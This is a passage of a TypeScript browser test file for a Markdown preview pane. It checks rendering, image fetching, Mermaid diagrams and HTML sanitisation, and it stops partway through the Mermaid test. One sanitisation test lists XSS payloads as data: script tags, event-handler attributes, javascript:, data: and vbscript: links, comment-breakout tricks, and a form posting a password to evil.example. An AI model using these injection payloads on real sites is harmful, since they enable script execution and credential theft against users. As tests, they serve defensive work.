// Herdr アプリの md-preview の場所を、headless の Chrome と本番と同じ CSP ヘッダーの下で開いて確かめる。
import { spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, realpathSync, rmSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import puppeteer, { type Browser, type BrowserContext, type Page, type Viewport } from "puppeteer-core";
import { build } from "vite";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, test, vi } from "vitest";
import type { Terminal } from "../../src/protocol/index.ts";
import { MAX_HIGHLIGHTS, MAX_MARKDOWN_IMAGES } from "../../src/web/markdown-dom.ts";
import { MAX_MARP_SLIDES, MAX_MERMAID_CHARS, MAX_MERMAID_DIAGRAMS } from "../../src/web/markdown-frontmatter.ts";
import { type Attach, type FakeExec, FakeFiles, FakeLayout, FakeSocket, terminal } from "../../src/web/test/fake-hub.ts";
import { type Bridge, builtPage, startBridge } from "./bridge.ts";
import { CHROME, DEVICES, FAKE_KEYBOARD, REPORT_VIOLATIONS } from "./chrome.ts";
import type { Connect } from "./machines.ts";
import { EVIL_SVG, HTML_NOT_IMAGE, makePng } from "./sample-files.ts";

const ROOT = join(import.meta.dirname, "../..");
/** 同時に動くほかのテストの dist とは分ける。 */
const BUILT = "dist/markdown-test";

const DISK = realpathSync(mkdtempSync(join(tmpdir(), "herdr-md-viewers-")));
const onDisk = (name: string) => join(DISK, name);

const block = (address: string, rest: object = {}) => ({ id: `p-${address}`, type: "block", content: { terminal: address }, ...rest });
const mdViewer = (id: string, name: string) => ({ id, type: "block", content: { mod: "md-preview", props: { file: onDisk(name) } } });

const TERMINALS: readonly Terminal[] = [terminal("t1", { title: "claude" })];
const layoutWith = (...docs: object[]) => ({
  spaces: [
    {
      id: "demo",
      name: "demo",
      tabs: [
        {
          id: "work",
          name: "work",
          root: {
            type: "row",
            children: [block("t1", { size: { weight: 0.45 } }), ...docs.map((doc) => ({ ...doc, size: { weight: 0.55 / docs.length } }))],
          },
        },
      ],
    },
  ],
});

const stripes = (width: number, height: number, hue: number) =>
  makePng(width, height, (x, y) => [(x * 255) / width, (y * 255) / height, hue, 255]);

const REMOTE_PNG = stripes(320, 180, 180);
/** curl が取ってくることにする、外の画像。 */
const REMOTE: Readonly<Record<string, Buffer>> = {
  "https://img.example.com/arch.png": REMOTE_PNG,
  "https://img.example.com/bomb.svg": EVIL_SVG,
};
const execs: { readonly argv: readonly string[]; readonly on?: string }[] = [];
/** 今動いている sh と、同時に動いていた数のいちばん多いとき。 */
let running = 0;
let mostRunning = 0;

/** 一時のフォルダを読む、決まった形の sh（sh -c <文> sh <パス> ...）は本物で動かし、curl は外のネットワークに出さずにテストの画像を返す。 */
const exec: FakeExec = async (params) => {
  execs.push(params);
  const [program = "", ...args] = params.argv;
  if (program === "curl") {
    const targetUrl = args.at(-1) ?? "";
    const body = args.at(-2) === "--" ? REMOTE[targetUrl] : undefined;
    const ok = body !== undefined;
    return {
      result: {
        code: ok ? 0 : 22,
        signal: null,
        stdout: body ? Buffer.from(body).toString("base64") : "",
        stderr: "",
        truncated: false,
        timed_out: false,
        ms: 1,
      },
    };
  }
  const targetPath = args[3] ?? "";
  const isOnDisk = targetPath === DISK || targetPath.startsWith(`${DISK}/`);
  if (program !== "sh" || !isOnDisk) {
    return { error: { code: -32602, message: "動かさない", data: { kind: "invalid_params", hint: "" } } };
  }
  // 本物の core と同じに、頼まれたものを並べて動かし、待つ間も止めない。止めると、画面が一度に頼む 4 枚の画像を
  // 1 つずつしか読めず、同じプロセスの中のサーバーと Chrome とのやり取りも待たせる。
  running++;
  mostRunning = Math.max(mostRunning, running);
  const ran = await new Promise<{ code: number | null; stdout: Buffer; stderr: Buffer }>((resolve) => {
    const child = spawn(program, args);
    const stdout: Buffer[] = [];
    const stderr: Buffer[] = [];
    child.stdout.on("data", (piece: Buffer) => stdout.push(piece));
    child.stderr.on("data", (piece: Buffer) => stderr.push(piece));
    child.on("close", (code) => resolve({ code, stdout: Buffer.concat(stdout), stderr: Buffer.concat(stderr) }));
  }).finally(() => running--);
  return {
    result: {
      code: ran.code,
      signal: null,
      stdout: ran.stdout.toString("base64"),
      stderr: ran.stderr.toString("base64"),
      truncated: false,
      timed_out: false,
      ms: 1,
    },
  };
};

const core = { silent: false, refuseHello: null, terminals: [...TERMINALS], files: new FakeFiles(), layout: new FakeLayout(), exec };

const box: Connect = (receive, closed) => {
  const socket = new FakeSocket("ws://core/ws/box", core);
  socket.addEventListener("message", (event) => receive(new Uint8Array((event as MessageEvent).data)));
  socket.addEventListener("close", () => closed(1011));
  socket.open();
  const answered = new Set<Attach>();
  return {
    write(bytes) {
      socket.send(bytes);
      for (const attach of socket.attaches) {
        if (answered.has(attach)) continue;
        answered.add(attach);
        socket.event("size", attach.terminal, { cols: attach.cols, rows: attach.rows });
        attach.accept();
        socket.data(attach.channel, `${attach.terminal}$ `);
      }
    },
    end() {},
  };
};

const until = <T>(read: () => T) => vi.waitUntil(read, { timeout: 10_000 });

describe.skipIf(!existsSync(CHROME))("md-preview", { timeout: 30_000 }, () => {
  let bridge: Bridge;
  let browser: Browser;
  let context: BrowserContext;
  let page: Page;
  let problems: string[];
  let externalRequests: string[];

  beforeAll(async () => {
    await build({ configFile: join(ROOT, "vite.config.ts"), root: join(ROOT, "src/web"), build: { outDir: join(ROOT, BUILT) }, logLevel: "warn" });
    bridge = await startBridge(0, { box }, () => builtPage(BUILT));
    browser = await puppeteer.launch({ executablePath: CHROME, headless: true });
    mkdirSync(onDisk("docs/shots"), { recursive: true });
    writeFileSync(onDisk("docs/shots/local.png"), stripes(240, 120, 60));
    writeFileSync(onDisk("shared.png"), stripes(160, 100, 210));
    writeFileSync(onDisk("docs/shots/bomb.svg"), EVIL_SVG);
    writeFileSync(onDisk("docs/shots/page.png"), HTML_NOT_IMAGE);
  }, 60_000);

  afterAll(async () => {
    await browser?.close();
    await bridge?.close();
    rmSync(DISK, { recursive: true, force: true });
  });

  beforeEach(() => {
    execs.length = 0;
    mostRunning = 0;
    problems = [];
    externalRequests = [];
  });

  afterEach(async () => {
    await context?.close();
    expect(externalRequests).toEqual([]);
    expect(problems).toEqual([]);
  });

  /**
   * `chunk` を渡すと、その名前を含むファイルを、`release` が済むまで止めてから届ける。`release` がなければ届かない
   * （配ったものが入れ替わったとき、通信が切れたとき）。
   */
  async function openSpace(
    viewport: Viewport,
    extraInitScript = "",
    chunk?: { readonly name: string; readonly release?: Promise<unknown> },
  ): Promise<void> {
    context = await browser.createBrowserContext();
    page = await context.newPage();
    page.setDefaultTimeout(10_000);
    page.on("pageerror", (error) => problems.push(String(error)));
    page.on("request", (request) => {
      const url = request.url();
      if (!url.startsWith(bridge.url) && !url.startsWith("blob:")) {
        externalRequests.push(url);
      }
    });
    if (chunk !== undefined) {
      await page.setRequestInterception(true);
      page.on("request", (request) => {
        if (!request.url().includes(chunk.name)) void request.continue();
        else if (chunk.release) void chunk.release.then(() => request.continue());
        else void request.abort();
      });
    }
    await page.exposeFunction("reportViolation", (what: string) => {
      // DOMPurify の中の DOMParser が、悪い HTML の on* 属性を見つけて出すもの。スクリプトは動かず、
      // on* 属性も DOMPurify が落とすので、この種類だけは出てよい。
      if (what.startsWith("script-src-attr")) return;
      problems.push(`CSP: ${what}`);
    });
    await page.evaluateOnNewDocument(`
      ${REPORT_VIOLATIONS};
      window.__copied = [];
      Object.defineProperty(navigator, "clipboard", {
        configurable: true,
        value: {
          writeText: async (text) => {
            window.__copied.push(text);
          },
        },
      });
      ${extraInitScript}
    `);
    await page.setViewport(viewport);
    if (viewport.hasTouch) await page.evaluateOnNewDocument(FAKE_KEYBOARD);
    await page.goto(bridge.url);
    await page.locator('[data-space="demo"]').click();
    await page.waitForFunction('document.querySelector(".xterm-screen")?.textContent.includes("$")');
  }

  const untilMarkdown = () =>
    page.waitForFunction('Boolean(document.querySelector(".markdown-host")?.shadowRoot?.querySelector("article.md"))');

  test("frontmatter・アラート・details・相対パスの画像・リンク・Shiki の色付け・コードと全文のコピーが CSP の下で動く", async () => {
    const source = [
      "---",
      "title: 設計メモ",
      "owner: team",
      "---",
      "# 見出し 1",
      "",
      "> [!NOTE]",
      "> ここが **要点** です。",
      "",
      "> [!WARNING]",
      "> 気をつけること。",
      "",
      "<details>",
      "<summary>詳しく見る</summary>",
      "",
      "折りたたみの本文。",
      "",
      "</details>",
      "",
      "![手元の図](./shots/local.png)",
      "![親フォルダの図](../shared.png)",
      "",
      "[公式の案内](https://example.com/guide)",
      "",
      "```ts",
      "const count: number = 42;",
      "```",
      "",
      "```mermaid",
      "graph TD",
      "  A --> B",
      "```",
      "",
    ].join("\n");
    writeFileSync(onDisk("docs/guide.md"), source);
    core.layout.write(layoutWith(mdViewer("doc", "docs/guide.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    await page.waitForFunction(`(() => {
      const root = document.querySelector(".markdown-host")?.shadowRoot;
      const imgs = [...(root?.querySelectorAll("img") ?? [])];
      const highlighted = root?.querySelector('code[data-highlighted="ts"]');
      const mermaidSvg = root?.querySelector('.md-mermaid-block[data-mermaid="rendered"] .md-mermaid-stage')?.shadowRoot?.querySelector("svg");
      return imgs.length === 2 && imgs.every((img) => img.complete && img.naturalWidth > 0) && Boolean(highlighted) && Boolean(mermaidSvg);
    })()`);

    const summary = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      const details = root.querySelector("details");
      const openBefore = details.open;
      details.querySelector("summary").click();
      const openAfter = details.open;
      const imgs = [...root.querySelectorAll("img")].map((img) => ({
        blob: img.src.startsWith("blob:"),
        width: img.naturalWidth,
        height: img.naturalHeight,
      }));
      const link = root.querySelector("a[href]");
      const tsCode = root.querySelector('code[data-highlighted="ts"]');
      const coloredSpans = [...tsCode.querySelectorAll("span")].filter((s) => s.style.color !== "").length;
      const mermaidSvg = root.querySelector('.md-mermaid-block[data-mermaid="rendered"] .md-mermaid-stage')?.shadowRoot?.querySelector("svg");
      const mermaidSvgText = mermaidSvg?.textContent ?? "";
      const mermaidRectHeight = Number(mermaidSvg?.querySelector("g.node rect")?.getAttribute("height") ?? 0);
      root.querySelector(".md-copy-btn").click();
      return {
        frontmatter: root.querySelector(".md-frontmatter")?.textContent ?? "",
        heading: root.querySelector("h1")?.textContent ?? "",
        alerts: [...root.querySelectorAll(".md-alert")].map((node) => [
          node.className,
          node.querySelector(".md-alert-title")?.textContent ?? "",
        ]),
        openBefore,
        openAfter,
        imgs,
        link: link && { href: link.getAttribute("href"), target: link.getAttribute("target"), rel: link.getAttribute("rel") },
        coloredSpans,
        mermaidRendered: Boolean(mermaidSvg),
        mermaidSvgText,
        mermaidRectHeight,
      };
    })()`)) as {
      frontmatter: string;
      heading: string;
      alerts: [string, string][];
      openBefore: boolean;
      openAfter: boolean;
      imgs: { blob: boolean; width: number; height: number }[];
      link: { href: string; target: string; rel: string } | null;
      coloredSpans: number;
      mermaidRendered: boolean;
      mermaidSvgText: string;
      mermaidRectHeight: number;
    };

    expect(summary.frontmatter).toBe("title: 設計メモ\nowner: team");
    expect(summary.heading).toBe("見出し 1");
    expect(summary.alerts).toEqual([
      ["md-alert md-alert-note", "Note"],
      ["md-alert md-alert-warning", "Warning"],
    ]);
    expect([summary.openBefore, summary.openAfter]).toEqual([false, true]);
    expect(summary.imgs).toEqual([
      { blob: true, width: 240, height: 120 },
      { blob: true, width: 160, height: 100 },
    ]);
    expect(summary.link).toEqual({
      href: "https://example.com/guide",
      target: "_blank",
      rel: "noopener noreferrer",
    });
    expect(summary.coloredSpans).toBeGreaterThan(0);
    expect(summary.mermaidRendered).toBe(true);
    expect(summary.mermaidSvgText).toContain("A");
    expect(summary.mermaidSvgText).toContain("B");
    // アプリの .row スタイルが計測に干渉していないこと（潰れると 24px になる）。
    expect(summary.mermaidRectHeight).toBeGreaterThanOrEqual(36);

    await page.locator('.viewer [aria-label="Copy all"]').click();
    const copied = (await page.evaluate("window.__copied")) as string[];
    expect(copied).toEqual(["const count: number = 42;\n", source]);
  });

  test("本文を組む部品が届かなかったら、黒いままにせず、読めなかったことと直し方を出す", async () => {
    writeFileSync(onDisk("docs/chunk.md"), "# 見出し\n\n本文。\n");
    core.layout.write(layoutWith(mdViewer("doc", "docs/chunk.md")));

    await openSpace(DEVICES.ipad, "", { name: "markdown-dom" });
    await page.waitForSelector(".viewer .state .err");
    expect(await page.$eval(".viewer .state .err", (el) => el.textContent)).toBe("Couldn't load the Markdown renderer. Reload the page.");
    // 本文は組めていない。それでも、場所が黒いままにはならない。
    expect(await page.evaluate('Boolean(document.querySelector(".markdown-host")?.shadowRoot?.querySelector("article.md"))')).toBe(false);
    // ファイルは読めているので、見出しは名前を出したままにする。
    expect(await page.$eval(".viewer .head .name", (el) => el.textContent)).toBe("chunk.md");
  });

  test("ネットの画像は初めは読まず枠と URL だけを出し、押すとマシンが curl で取ってきて blob で描く", async () => {
    writeFileSync(onDisk("docs/remote.md"), "# 外の図\n\n![構成図](https://img.example.com/arch.png)\n");
    core.layout.write(layoutWith(mdViewer("doc", "docs/remote.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();

    const beforeClick = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      return {
        imgCount: root.querySelectorAll("img").length,
        alt: root.querySelector(".md-remote-alt")?.textContent ?? "",
        url: root.querySelector(".md-remote-url")?.textContent ?? "",
        button: root.querySelector(".md-remote-btn")?.textContent ?? "",
      };
    })()`)) as { imgCount: number; alt: string; url: string; button: string };

    expect(beforeClick).toEqual({
      imgCount: 0,
      alt: "構成図",
      url: "https://img.example.com/arch.png",
      button: "Read image on the machine",
    });
    expect(execs.filter(({ argv }) => argv[0] === "curl")).toEqual([]);

    await page.evaluate('document.querySelector(".markdown-host").shadowRoot.querySelector(".md-remote-btn").click()');
    await page.waitForFunction(`(() => {
      const img = document.querySelector(".markdown-host")?.shadowRoot?.querySelector("img");
      return Boolean(img && img.complete && img.naturalWidth === 320);
    })()`);

    expect(execs.filter(({ argv }) => argv[0] === "curl").map(({ argv }) => [argv[0], argv.at(-2), argv.at(-1)])).toEqual([
      ["curl", "--", "https://img.example.com/arch.png"],
    ]);
  });

  test("本文の SVG は、手元のものも curl で取ったものも無害にしてから描き、画像でない中身は断る", async () => {
    writeFileSync(
      onDisk("docs/svg.md"),
      ["# 図", "", "![手元の図](./shots/bomb.svg)", "![画像でない](./shots/page.png)", "![外の図](https://img.example.com/bomb.svg)", ""].join("\n"),
    );
    core.layout.write(layoutWith(mdViewer("doc", "docs/svg.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    // 手元の SVG が描けて、画像でないものは断られるまで待つ。
    await page.waitForFunction(`(() => {
      const root = document.querySelector(".markdown-host")?.shadowRoot;
      const img = root?.querySelector("img");
      const note = root?.querySelector(".md-image-note.err");
      return Boolean(img && img.complete && img.naturalWidth === 120 && note);
    })()`);
    expect(await page.evaluate('document.querySelector(".markdown-host").shadowRoot.querySelector(".md-image-note.err").textContent')).toBe(
      "Couldn't load image: 画像でない",
    );

    // 外の図は、人が押したときだけマシンが curl で取る。
    await page.evaluate('document.querySelector(".markdown-host").shadowRoot.querySelector(".md-remote-btn").click()');
    await page.waitForFunction(`(() => {
      const imgs = [...(document.querySelector(".markdown-host")?.shadowRoot?.querySelectorAll("img") ?? [])];
      return imgs.length === 2 && imgs.every((img) => img.complete && img.naturalWidth === 120);
    })()`);

    const audit = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      return { urls: [...root.querySelectorAll("img")].map((img) => img.src), pwned: window.__pwned ?? null };
    })()`)) as { urls: string[]; pwned: unknown };
    expect(audit.pwned).toBeNull();
    expect(audit.urls.map((url) => url.startsWith("blob:"))).toEqual([true, true]);

    // 手元のものと外のものの、どちらの blob を新しいタブで開いても、危ないものは残っていない。
    for (const blobUrl of audit.urls) {
      const tab = await context.newPage();
      await tab.goto(blobUrl);
      const asDocument = (await tab.evaluate(
        "({ markup: document.documentElement.outerHTML, pwned: window.__pwned ?? null, root: document.documentElement.localName })",
      )) as { markup: string; pwned: unknown; root: string };
      await tab.close();
      expect(asDocument.pwned).toBeNull();
      expect(asDocument.root).toBe("svg");
      for (const gone of ["<script", "IN_SVG_SCRIPT", "onload", "IN_SVG_ONLOAD", "foreignObject", "IN_FOREIGN_OBJECT", "@import", "evil.example.com"]) {
        expect(asDocument.markup).not.toContain(gone);
      }
      expect(asDocument.markup).toContain("circle");
    }
  });

  test("悪い HTML（script・style・iframe・object・embed・on 属性・javascript: と data: のリンクと画像・フォーム）がどれも残らず、リンクを押してもこのページの中で何も動かない", async () => {
    const evil = [
      "# 安全の確かめ",
      "",
      '<script>window.__pwned = "IN_SCRIPT_TAG";</script>',
      '<script src="https://evil.example/x.js"></script>',
      "<style>body { display: none !important; }</style>",
      '<p style="position:fixed;inset:0;background:red" onclick="window.__pwned=\'click\'" onmouseover="window.__pwned=\'over\'">安全な段落</p>',
      '<img src="missing-local" onerror="window.__pwned=\'onerror\'" onload="window.__pwned=\'onload\'">',
      '<img src="data:image/png;base64,iVBORw0KGgo=" alt="data画像">',
      '<img src="javascript:window.__pwned=\'imgjs\'" alt="js画像">',
      '<details open ontoggle="window.__pwned=\'toggle\'"><summary onclick="window.__pwned=\'sum\'">詳細</summary>中身</details>',
      '<iframe src="https://evil.example/frame">枠の中</iframe>',
      '<iframe srcdoc="<script>parent.__pwned=\'srcdoc\'</script>"></iframe>',
      '<object data="https://evil.example/obj">obj</object>',
      '<embed src="https://evil.example/emb">',
      '<svg onload="window.__pwned=\'svg\'"><script>window.__pwned="IN_SVG_SCRIPT"</script></svg>',
      '<math><mtext onclick="window.__pwned=\'math\'">x</mtext></math>',
      '<form action="https://evil.example/steal" method="post"><input name="pw" value="1"><textarea>t</textarea><select><option>o</option></select><button type="submit">盗む</button></form>',
      "",
      "[JS1](javascript:window.__pwned='mdjs')",
      '<a href="javascript:window.__pwned=\'htmljs\'">JS2</a>',
      '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:window.__pwned=\'entjs\'">JS3</a>',
      "[DATA1](data:text/html,<script>alert(1)</script>)",
      '<a href="data:text/html,<script>alert(1)</script>">DATA2</a>',
      '<a href="vbscript:msgbox(1)">VBS</a>',
      '<a href="/api/unregister">内部API</a>',
      '<a href="./guide.md">相対リンク</a>',
      '<a href="#top">ページ内</a>',
      "[外への安全なリンク](https://safe.example/ok)",
      "",
      // HTML5 のパーサーは、この 3 つでもコメントを閉じる。後ろの on* 属性も DOMPurify が落とす。
      "<!--><img src=x onerror=\"window.__pwned='bang1'\">",
      "",
      "<!---><img src=y onerror=\"window.__pwned='bang2'\">",
      "",
      "<!-- --!><img src=z onclick=\"window.__pwned='bang3'\">",
      "",
    ].join("\n");
    writeFileSync(onDisk("docs/evil.md"), evil);
    core.layout.write(layoutWith(mdViewer("doc", "docs/evil.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    const urlBefore = page.url();

    const audit = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      const forbidden = root.querySelectorAll(
        "script, style, iframe, object, embed, form, input, button, select, textarea, option, fieldset, svg, math, base, link, meta",
      );
      const badAttrs = [];
      for (const el of root.querySelectorAll("*")) {
        for (const attr of el.attributes) {
          const name = attr.name.toLowerCase();
          const value = attr.value.toLowerCase().trim();
          if (
            name.startsWith("on") ||
            name === "style" ||
            name === "srcdoc" ||
            name === "action" ||
            name === "formaction" ||
            value.startsWith("javascript:") ||
            value.startsWith("vbscript:") ||
            value.startsWith("data:")
          ) {
            badAttrs.push(\`\${el.tagName.toLowerCase()}[\${attr.name}=\${attr.value}]\`);
          }
        }
      }
      const anchors = [...root.querySelectorAll("a")].map((a) => ({
        text: a.textContent,
        href: a.getAttribute("href"),
        target: a.getAttribute("target"),
        rel: a.getAttribute("rel"),
      }));
      // href を外されたリンクと段落をすべて押しても、このページの中で何も起きないことを確かめる。
      for (const a of root.querySelectorAll("a:not([href])")) a.click();
      root.querySelector("p")?.click();
      return {
        forbiddenCount: forbidden.length,
        badAttrs,
        anchors,
        bodyText: root.textContent ?? "",
        pwned: window.__pwned ?? null,
      };
    })()`)) as {
      forbiddenCount: number;
      badAttrs: string[];
      anchors: { text: string | null; href: string | null; target: string | null; rel: string | null }[];
      bodyText: string;
      pwned: unknown;
    };

    expect(audit.forbiddenCount).toBe(0);
    expect(audit.badAttrs).toEqual([]);
    expect(audit.pwned).toBeNull();
    expect(audit.bodyText).toContain("安全な段落");
    expect(audit.bodyText).not.toContain("IN_SCRIPT_TAG");
    expect(audit.bodyText).not.toContain("IN_SVG_SCRIPT");
    expect(audit.bodyText).not.toContain("display: none");
    expect(audit.bodyText).not.toContain("盗む");
    expect(audit.anchors.filter((a) => a.href !== null)).toEqual([
      {
        text: "外への安全なリンク",
        href: "https://safe.example/ok",
        target: "_blank",
        rel: "noopener noreferrer",
      },
    ]);
    expect(audit.anchors.filter((a) => a.href === null).length).toBeGreaterThanOrEqual(7);
    expect(page.url()).toBe(urlBefore);
    expect((await context.pages()).length).toBe(1);
  });

  test("時刻だけ変わって本文が同じなら、読み直しても、ローカルの画像が「読んでいます」のまま固まらない", async () => {
    const source = "# 同じ本文\n\n![手元の図](./shots/local.png)\n";
    const file = onDisk("docs/touched.md");
    writeFileSync(file, source);
    core.layout.write(layoutWith(mdViewer("doc", "docs/touched.md")));

    // 5 秒ごとの見直しタイマーを 250 ミリ秒に縮めて確かめる。
    await openSpace(
      DEVICES.desktop,
      "const realSetInterval = setInterval; setInterval = (fn, ms, ...rest) => realSetInterval(fn, ms === 5000 ? 250 : ms, ...rest);",
    );
    await untilMarkdown();
    const drawn = `(() => {
      const root = document.querySelector(".markdown-host")?.shadowRoot;
      const imgs = [...(root?.querySelectorAll("img") ?? [])];
      return imgs.length === 1 && imgs.every((img) => img.complete && img.naturalWidth > 0);
    })()`;
    await page.waitForFunction(drawn);

    /** 本文を読んだ回数。dd のかたまりは `sh -c <文> sh <パス> <skip> <count>`。 */
    const bodyReads = () => execs.filter(({ argv }) => argv[0] === "sh" && argv[2]?.includes("exec dd") && argv[4] === file).length;
    const before = bodyReads();
    // touch と同じに、更新時刻だけを変える。
    const later = Date.now() / 1000 + 60;
    utimesSync(file, later, later);
    // 指紋が変わったので、読み直しが 1 度は走る。
    await until(() => bodyReads() > before);
    // 読み直したあとも、画像はそのまま出ている。
    await new Promise((resolve) => setTimeout(resolve, 500));
    expect(await page.evaluate(drawn)).toBe(true);
    expect(
      await page.evaluate('document.querySelector(".markdown-host").shadowRoot.querySelector("article.md").textContent.includes("画像を読んでいます")'),
    ).toBe(false);
  });

  test("コードの塊が多すぎるときは、決めた数までで色付けをやめ、残りはそのまま出す", async () => {
    const blocks = Array.from({ length: MAX_HIGHLIGHTS + 1 }, (_, at) => `\`\`\`ts\nconst n${at}: number = ${at};\n\`\`\`\n`);
    writeFileSync(onDisk("docs/many.md"), `# たくさんのコード\n\n${blocks.join("\n")}`);
    core.layout.write(layoutWith(mdViewer("doc", "docs/many.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    const counts = () =>
      page.evaluate(`(() => {
        const root = document.querySelector(".markdown-host").shadowRoot;
        return [root.querySelectorAll(".md-code-block").length, root.querySelectorAll('code[data-highlighted="ts"]').length];
      })()`) as Promise<[number, number]>;
    await until(async () => (await counts())[1] === MAX_HIGHLIGHTS);
    // 待っても、最後の 1 つには色が付かない。
    await new Promise((resolve) => setTimeout(resolve, 500));
    expect(await counts()).toEqual([MAX_HIGHLIGHTS + 1, MAX_HIGHLIGHTS]);
  });

  test("入れ子の pre は外側だけを囲み、リンクの title は、いつも本当の行き先にする", async () => {
    const source = [
      "<pre><pre><code>const a = 1;</code></pre></pre>",
      "",
      "[安全そうな案内](https://evil.example/go \"https://safe.example\")",
      "",
    ].join("\n");
    writeFileSync(onDisk("docs/nested.md"), source);
    core.layout.write(layoutWith(mdViewer("doc", "docs/nested.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    const seen = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      const link = root.querySelector("a[href]");
      return {
        blocks: root.querySelectorAll(".md-code-block").length,
        buttons: root.querySelectorAll(".md-copy-btn").length,
        href: link?.getAttribute("href") ?? "",
        title: link?.getAttribute("title") ?? "",
      };
    })()`)) as { blocks: number; buttons: number; href: string; title: string };
    expect(seen.blocks).toBe(1);
    expect(seen.buttons).toBe(1);
    expect(seen.title).toBe(seen.href);
    expect(seen.href).toBe("https://evil.example/go");
  });

  test("別の Markdown に替えると、下の帯の「コピーしました」を引き継がない", async () => {
    writeFileSync(onDisk("docs/one.md"), "# ひとつめ\n");
    writeFileSync(onDisk("docs/two.md"), "# ふたつめ\n");
    core.layout.write(layoutWith(mdViewer("doc1", "docs/one.md"), mdViewer("doc2", "docs/two.md")));

    await openSpace(DEVICES.iphone);
    await page.waitForSelector(".terminals .tab:nth-child(3)");
    const tap = async (selector: string) => {
      const { x, y, width, height } = await page.$eval(selector, (node) => node.getBoundingClientRect().toJSON() as Record<string, number>);
      await page.touchscreen.tap((x ?? 0) + (width ?? 0) / 2, (y ?? 0) + (height ?? 0) / 2);
    };
    const keysLabel = () => page.evaluate('document.querySelector(".viewer-keys button")?.textContent ?? ""');

    await tap(".terminals .tab:nth-child(2)");
    await untilMarkdown();
    await until(async () => (await keysLabel()) === "Copy all");
    await tap('.viewer-keys [aria-label="Copy all"]');
    await until(async () => (await keysLabel()) === "Copied");

    // 隣の Markdown に替える。帯は、その Markdown の分に作り直す。
    await tap(".terminals .tab:nth-child(3)");
    await page.waitForFunction('document.querySelector(".markdown-host")?.shadowRoot?.querySelector("h1")?.textContent === "ふたつめ"');
    expect(await keysLabel()).toBe("Copy all");
  });

  test("ファイルを書き換えると見直しで新しい本文に描き直され、iPhone では下の帯から全文をコピーできる", async () => {
    writeFileSync(onDisk("docs/live.md"), "# 書き換え前\n\n最初の文。\n");
    core.layout.write(layoutWith(mdViewer("doc", "docs/live.md")));

    // 5 秒ごとの見直しタイマーを 250 ミリ秒に縮めて確かめる。
    await openSpace(
      DEVICES.iphone,
      "const realSetInterval = setInterval; setInterval = (fn, ms, ...rest) => realSetInterval(fn, ms === 5000 ? 250 : ms, ...rest);",
    );
    const [x, y] = (await page.evaluate(`(() => {
      const r = document.querySelector(".terminals .tab:nth-child(2)").getBoundingClientRect();
      return [r.x + r.width / 2, r.y + r.height / 2];
    })()`)) as [number, number];
    await page.touchscreen.tap(x, y);
    await untilMarkdown();

    await until(
      async () =>
        ((await page.evaluate('document.querySelector(".markdown-host")?.shadowRoot?.querySelector("h1")?.textContent')) as string) ===
        "書き換え前",
    );
    expect(await page.evaluate("document.activeElement.tagName")).not.toBe("TEXTAREA");

    writeFileSync(onDisk("docs/live.md"), "# 書き換え後\n\n新しい文を足しました。\n");
    await until(
      async () =>
        ((await page.evaluate('document.querySelector(".markdown-host")?.shadowRoot?.querySelector("h1")?.textContent')) as string) ===
        "書き換え後",
    );

    const [kx, ky] = (await page.evaluate(`(() => {
      const r = document.querySelector('.viewer-keys [aria-label="Copy all"]').getBoundingClientRect();
      return [r.x + r.width / 2, r.y + r.height / 2];
    })()`)) as [number, number];
    await page.touchscreen.tap(kx, ky);
    await until(async () =>
      ((await page.evaluate("window.__copied")) as string[]).includes("# 書き換え後\n\n新しい文を足しました。\n"),
    );
  });

  test("Mermaid は複数の図を Shadow DOM に描き、描けない図と上限を超えた図はわけを出してコードのまま見せる", async () => {
    const source = [
      "# Mermaid の確かめ",
      "",
      "```mermaid",
      "sequenceDiagram",
      "  Alice->>Bob: こんにちは",
      "  Bob-->>Alice: 了解",
      "```",
      "",
      "```mermaid",
      "flowchart TD",
      "  A --> --> ??? broken",
      "```",
      "",
      "```mermaid",
      `flowchart TD\n  A["${"x".repeat(MAX_MERMAID_CHARS + 10)}"]`,
      "```",
      "",
    ].join("\n");
    writeFileSync(onDisk("docs/mermaid-states.md"), source);
    core.layout.write(layoutWith(mdViewer("doc", "docs/mermaid-states.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    await page.waitForFunction(`(() => {
      const root = document.querySelector(".markdown-host")?.shadowRoot;
      const blocks = [...(root?.querySelectorAll(".md-mermaid-block") ?? [])];
      return blocks.length === 3 && blocks.every((b) => b.dataset.mermaid && b.dataset.mermaid !== "rendering");
    })()`);

    const states = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      const [ok, bad, huge] = [...root.querySelectorAll(".md-mermaid-block")];
      const svg = ok.querySelector(".md-mermaid-stage")?.shadowRoot?.querySelector("svg");
      return {
        okState: ok.dataset.mermaid,
        okHasSvg: Boolean(svg),
        okText: svg?.textContent ?? "",
        badState: bad.dataset.mermaid,
        badError: bad.querySelector(".md-mermaid-error")?.textContent ?? "",
        badCode: bad.querySelector("pre code")?.textContent ?? "",
        badPreHidden: bad.querySelector("pre")?.hidden ?? true,
        hugeState: huge.dataset.mermaid,
        hugeNote: huge.querySelector(".md-mermaid-note")?.textContent ?? "",
        hugeCodeLen: huge.querySelector("pre code")?.textContent?.length ?? 0,
      };
    })()`)) as {
      okState: string;
      okHasSvg: boolean;
      okText: string;
      badState: string;
      badError: string;
      badCode: string;
      badPreHidden: boolean;
      hugeState: string;
      hugeNote: string;
      hugeCodeLen: number;
    };

    expect(states.okState).toBe("rendered");
    expect(states.okHasSvg).toBe(true);
    expect(states.okText).toContain("Alice");
    expect(states.okText).toContain("Bob");
    expect(states.badState).toBe("failed");
    expect(states.badError).toContain("Couldn't draw Mermaid diagram:");
